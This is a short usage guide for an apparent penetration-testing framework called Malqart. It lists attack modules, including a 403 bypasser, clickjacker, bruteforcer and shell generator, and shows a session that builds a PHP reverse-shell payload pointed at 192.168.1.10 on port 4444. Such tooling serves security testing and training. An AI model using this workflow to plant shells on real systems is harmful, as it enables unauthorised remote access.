This section provides a quick overview of how to use the main launcher (`malqart.py`).

1.  **Launch:**
    ```bash
    python3 malqart.py
    ```
    You will see the `malqart > ` prompt.

2.  **List Modules:**
    ```text
    malqart > list_modules
    Available Modules:
      - 403_bypasser
      - android_exporter
      - clickjacker
      - cvss
      - nvdscanner
      - shell
      - subdomain_enum
      - bruteforcer
    ```

3.  **Use a Module:**
    ```text
    malqart > use shell
    [*] Launching Malqart_shell_module/Malqart_shell_module.py...
    MalqartShell > use php
    MalqartShell > set IP 192.168.1.10
    MalqartShell > set PORT 4444
    MalqartShell > run
    [+] Payload saved as: shell.php
    MalqartShell > exit
    ```

4.  **Exit Framework:**
    ```text
    malqart > exit
    ```

Each module has its own `help` command for specific instructions.

